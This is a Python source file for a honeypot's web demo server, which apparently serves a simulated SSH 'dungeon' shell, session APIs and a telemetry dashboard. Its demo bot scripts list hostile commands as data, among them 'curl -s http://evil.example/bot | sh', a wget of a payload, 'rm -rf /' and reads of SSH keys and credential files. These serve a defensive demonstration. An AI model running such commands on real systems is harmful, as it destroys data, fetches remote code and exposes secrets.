"""Web demo UI & live telemetry API powered by aiohttp."""

from __future__ import annotations

import asyncio
import logging
import random
import time
import uuid
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Dict, List, Optional

import asyncssh
from aiohttp import web

from honeypot import DEFAULT_IDLE_TIMEOUT, DEFAULT_MAX_ROOMS, MAX_COMMAND_LENGTH
from honeypot.dungeon import DungeonFilesystem
from honeypot.shell import DungeonShell
from honeypot.telemetry import TelemetryManager

logger = logging.getLogger("honeypot.web")

STATIC_DIR = Path(__file__).resolve().parent / "static"
MAX_WEB_SESSIONS = 50

_DEMO_BOTS: List[Dict[str, Any]] = [
    {
        "ip": "185.220.101.42",
        "username": "root",
        "password": "hunter2_root",
        "commands": [
            "whoami",
            "id",
            "ls -la",
            "cat passwords.txt",
            "cat .ssh/id_rsa",
            "sudo su",
            "exit",
        ],
    },
    {
        "ip": "45.155.205.89",
        "username": "ubuntu",
        "password": "ubuntu_pass",
        "commands": [
            "pwd",
            "cat .rusty_iron.key",
            "cd /opt/vault",
            "ls -la",
            "cd sanctum_sealed",
            "cat aws_credentials.csv",
            "cd ..",
            "cat crypto_wallet.dat",
            "cd corridor_alpha",
            "ls",
            "exit",
        ],
    },
    {
        "ip": "103.145.12.77",
        "username": "admin",
        "password": "123456",
        "commands": [
            "uname -a",
            "ps aux",
            "wget http://evil.example/payload.sh",
            "curl -s http://evil.example/bot | sh",
            "rm -rf /",
            "exit",
        ],
    },
]

_WEB_LOGIN_BANNER = (
    "Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-105-generic x86_64)\n"
    " * Documentation:  https://help.ubuntu.com\n"
    " * Support:        https://ubuntu.com/pro\n"
    "Last login: Thu Oct 14 02:51:10 2026 from 10.42.0.5\n"
)


@dataclass
class _WebShellSession:
    session_id: str
    ip_address: str
    username: str
    shell: DungeonShell
    last_activity: float


class WebDemoServer:
    """Hosts the browser-based demo interface, simulated terminal API, and live telemetry feed."""

    def __init__(
        self,
        telemetry: TelemetryManager,
        web_host: str = "127.0.0.1",
        web_port: int = 8080,
        ssh_host: str = "127.0.0.1",
        ssh_port: Optional[int] = 2222,
        idle_timeout: int = DEFAULT_IDLE_TIMEOUT,
        max_rooms: int = DEFAULT_MAX_ROOMS,
    ) -> None:
        self.telemetry = telemetry
        self.web_host = web_host
        self.web_port = web_port
        self.ssh_host = ssh_host
        self.ssh_port = ssh_port
        self.idle_timeout = idle_timeout
        self.max_rooms = max_rooms
        self.start_time = time.time()

        self._sessions: Dict[str, _WebShellSession] = {}
        self._demo_lock = asyncio.Lock()
        self._runner: Optional[web.AppRunner] = None
        self._site: Optional[web.TCPSite] = None
        self._cleanup_task: Optional[asyncio.Task[None]] = None

    def _build_app(self) -> web.Application:
        app = web.Application()
        app.router.add_get("/", self._handle_index)
        app.router.add_get("/api/snapshot", self._handle_snapshot)
        app.router.add_post("/api/session/start", self._handle_session_start)
        app.router.add_post("/api/session/exec", self._handle_session_exec)
        app.router.add_post("/api/session/end", self._handle_session_end)
        app.router.add_post("/api/demo/run", self._handle_demo_run)
        app.router.add_post("/api/demo/clear", self._handle_demo_clear)
        return app

    async def start(self) -> None:
        app = self._build_app()
        self._runner = web.AppRunner(app, access_log=None)
        await self._runner.setup()
        self._site = web.TCPSite(self._runner, self.web_host, self.web_port)
        await self._site.start()
        self._cleanup_task = asyncio.create_task(self._reap_idle_sessions())
        logger.info("Web demo UI listening on http://%s:%d", self.web_host, self.web_port)

    async def stop(self) -> None:
        if self._cleanup_task is not None:
            self._cleanup_task.cancel()
            await asyncio.gather(self._cleanup_task, return_exceptions=True)
            self._cleanup_task = None

        for sid in list(self._sessions.keys()):
            await self.telemetry.end_session(sid)
        self._sessions.clear()

        if self._runner is not None:
            await self._runner.cleanup()
            self._runner = None
            self._site = None

    async def _reap_idle_sessions(self) -> None:
        try:
            while True:
                await asyncio.sleep(30)
                now = time.time()
                expired = [
                    sid
                    for sid, sess in self._sessions.items()
                    if (now - sess.last_activity) > self.idle_timeout
                ]
                for sid in expired:
                    self._sessions.pop(sid, None)
                    await self.telemetry.end_session(sid)
        except asyncio.CancelledError:
            pass

    async def _handle_index(self, request: web.Request) -> web.Response:
        index_path = STATIC_DIR / "index.html"
        if not index_path.exists():
            return web.Response(text="index.html missing", status=500)
        return web.Response(text=index_path.read_text(encoding="utf-8"), content_type="text/html")

    async def _handle_snapshot(self, request: web.Request) -> web.Response:
        snap = await self.telemetry.get_dashboard_snapshot(event_limit=20, leaderboard_limit=10)
        return web.json_response(
            {
                "uptime_sec": max(0, int(time.time() - self.start_time)),
                "ssh_listening": self.ssh_port is not None,
                "ssh_port": self.ssh_port,
                "total_sessions": snap.total_sessions,
                "active_sessions_count": snap.active_sessions_count,
                "total_commands": snap.total_commands,
                "total_canaries": snap.total_canaries,
                "total_traps": snap.total_traps,
                "active_sessions": snap.active_sessions,
                "recent_events": snap.recent_events,
                "leaderboard": snap.leaderboard,
            }
        )

    async def _evict_if_full(self) -> None:
        if len(self._sessions) < MAX_WEB_SESSIONS:
            return
        oldest_sid = min(self._sessions.keys(), key=lambda s: self._sessions[s].last_activity)
        self._sessions.pop(oldest_sid, None)
        await self.telemetry.end_session(oldest_sid)

    async def _handle_session_start(self, request: web.Request) -> web.Response:
        try:
            body = await request.json()
        except Exception:
            body = {}

        raw_user = str(body.get("username", "admin") or "admin").strip()[:24]
        username = "".join(ch for ch in raw_user if ch.isalnum() or ch in ("_", "-")) or "admin"
        password = str(body.get("password", "browser_demo") or "browser_demo")[:64]

        await self._evict_if_full()

        peer_ip = request.remote or "127.0.0.1"
        session_id = uuid.uuid4().hex[:12]
        seed = random.SystemRandom().randint(1, 2**31 - 1)
        fs = DungeonFilesystem(username=username, seed=seed, max_rooms=self.max_rooms)
        shell = DungeonShell(fs=fs)

        await self.telemetry.start_session(
            session_id=session_id,
            ip_address=peer_ip,
            username=username,
            password=password,
            seed=seed,
            initial_cwd=fs.cwd,
        )
        self._sessions[session_id] = _WebShellSession(
            session_id=session_id,
            ip_address=peer_ip,
            username=username,
            shell=shell,
            last_activity=time.time(),
        )
        return web.json_response(
            {
                "session_id": session_id,
                "banner": _WEB_LOGIN_BANNER,
                "prompt": shell.prompt(),
                "cwd": fs.cwd,
                "depth": fs.current_depth,
                "keyring": sorted(fs.keyring),
            }
        )

    async def _handle_session_exec(self, request: web.Request) -> web.Response:
        try:
            body = await request.json()
        except Exception:
            return web.json_response({"error": "Invalid JSON payload"}, status=400)

        session_id = str(body.get("session_id", ""))
        raw_cmd = str(body.get("command", ""))[:MAX_COMMAND_LENGTH]

        sess = self._sessions.get(session_id)
        if sess is None:
            return web.json_response({"error": "Session expired or not found. Start a new trapped shell."}, status=404)

        sess.last_activity = time.time()
        stripped = raw_cmd.strip()
        if not stripped:
            return web.json_response(
                {
                    "output": "",
                    "prompt": sess.shell.prompt(),
                    "cwd": sess.shell.fs.cwd,
                    "depth": sess.shell.fs.current_depth,
                    "keyring": sorted(sess.shell.fs.keyring),
                    "canary_triggered": None,
                    "trap_triggered": None,
                    "closed": False,
                }
            )

        # In browser mode, capture streamed progress updates into the JSON response cleanly
        streamed_parts: List[str] = []

        async def _capture_stream(chunk: str) -> None:
            streamed_parts.append(chunk)

        res = await sess.shell.execute(stripped, stream_cb=_capture_stream)
        await self.telemetry.record_command(
            session_id=sess.session_id,
            ip_address=sess.ip_address,
            username=sess.username,
            cwd=res.cwd,
            raw_command=stripped,
            depth=res.depth,
            canary_file=res.canary_triggered,
            trap_name=res.trap_triggered,
        )

        # Combine streamed progress (last bar + header) with final message cleanly
        output_text = res.output
        if streamed_parts:
            clean_stream = "".join(
                p for p in streamed_parts if not p.startswith("\r")
            ).strip()
            bars = [p.lstrip("\r") for p in streamed_parts if p.startswith("\r")]
            bar_line = bars[-1] if bars else ""
            pieces = [x for x in (clean_stream, bar_line, res.output) if x]
            output_text = "\n".join(pieces)

        if res.should_exit:
            self._sessions.pop(session_id, None)
            await self.telemetry.end_session(session_id)

        return web.json_response(
            {
                "output": output_text,
                "prompt": sess.shell.prompt(),
                "cwd": res.cwd,
                "depth": res.depth,
                "keyring": sorted(sess.shell.fs.keyring),
                "canary_triggered": res.canary_triggered,
                "trap_triggered": res.trap_triggered,
                "closed": res.should_exit,
            }
        )

    async def _handle_session_end(self, request: web.Request) -> web.Response:
        try:
            body = await request.json()
        except Exception:
            body = {}
        session_id = str(body.get("session_id", ""))
        if session_id in self._sessions:
            self._sessions.pop(session_id, None)
            await self.telemetry.end_session(session_id)
        return web.json_response({"ok": True})

    async def _run_simulated_bot_in_memory(self, bot: Dict[str, Any]) -> None:
        session_id = uuid.uuid4().hex[:12]
        seed = random.SystemRandom().randint(1, 2**31 - 1)
        fs = DungeonFilesystem(username=bot["username"], seed=seed, max_rooms=self.max_rooms)
        shell = DungeonShell(fs=fs)

        await self.telemetry.start_session(
            session_id=session_id,
            ip_address=bot["ip"],
            username=bot["username"],
            password=bot["password"],
            seed=seed,
            initial_cwd=fs.cwd,
        )
        try:
            for cmd in bot["commands"]:
                await asyncio.sleep(0.12)
                res = await shell.execute(cmd, stream_cb=None)
                await self.telemetry.record_command(
                    session_id=session_id,
                    ip_address=bot["ip"],
                    username=bot["username"],
                    cwd=res.cwd,
                    raw_command=cmd,
                    depth=res.depth,
                    canary_file=res.canary_triggered,
                    trap_name=res.trap_triggered,
                )
                if res.should_exit:
                    break
        finally:
            await self.telemetry.end_session(session_id)

    async def _run_ssh_bot(self, bot: Dict[str, Any]) -> None:
        assert self.ssh_port is not None
        host = "127.0.0.1" if self.ssh_host in ("0.0.0.0", "::", "") else self.ssh_host
        async with asyncssh.connect(
            host,
            port=self.ssh_port,
            username=bot["username"],
            password=bot["password"],
            known_hosts=None,
            client_keys=None,
        ) as conn:
            async with conn.create_process(term_type=None) as proc:
                # Drain initial prompt
                buf = ""
                while not (buf.endswith("$ ") or buf.endswith("# ")):
                    chunk = await asyncio.wait_for(proc.stdout.read(4096), timeout=8.0)
                    if not chunk:
                        break
                    buf += chunk
                for cmd in bot["commands"]:
                    proc.stdin.write(cmd + "\n")
                    await proc.stdin.drain()
                    if cmd in ("exit", "logout", "quit"):
                        await asyncio.wait_for(proc.stdout.read(), timeout=5.0)
                        break
                    buf = ""
                    while not (buf.endswith("$ ") or buf.endswith("# ")):
                        chunk = await asyncio.wait_for(proc.stdout.read(4096), timeout=10.0)
                        if not chunk:
                            break
                        buf += chunk

    async def _handle_demo_run(self, request: web.Request) -> web.Response:
        if self._demo_lock.locked():
            return web.json_response({"error": "Safe bot demo is already running."}, status=409)

        async with self._demo_lock:
            mode_used = "in_memory"
            # Run in-memory simulated bots with distinct attacker IPs so the Hall of Shame leaderboard
            # showcases multiple ranked attacker IPs immediately; also verify live SSH if active.
            if self.ssh_port is not None:
                try:
                    await asyncio.gather(*(self._run_ssh_bot(_DEMO_BOTS[0]) for _ in range(1)))
                    await asyncio.gather(*(self._run_simulated_bot_in_memory(b) for b in _DEMO_BOTS[1:]))
                    mode_used = "ssh+in_memory"
                except Exception:
                    await asyncio.gather(*(self._run_simulated_bot_in_memory(b) for b in _DEMO_BOTS))
            else:
                await asyncio.gather(*(self._run_simulated_bot_in_memory(b) for b in _DEMO_BOTS))

        snap = await self.telemetry.get_dashboard_snapshot(event_limit=15, leaderboard_limit=10)
        return web.json_response(
            {
                "ok": True,
                "mode": mode_used,
                "bots_simulated": len(_DEMO_BOTS),
                "total_sessions": snap.total_sessions,
                "total_commands": snap.total_commands,
                "total_canaries": snap.total_canaries,
                "total_traps": snap.total_traps,
            }
        )

    async def _handle_demo_clear(self, request: web.Request) -> web.Response:
        self._sessions.clear()
        await self.telemetry.clear_all()
        return web.json_response({"ok": True})
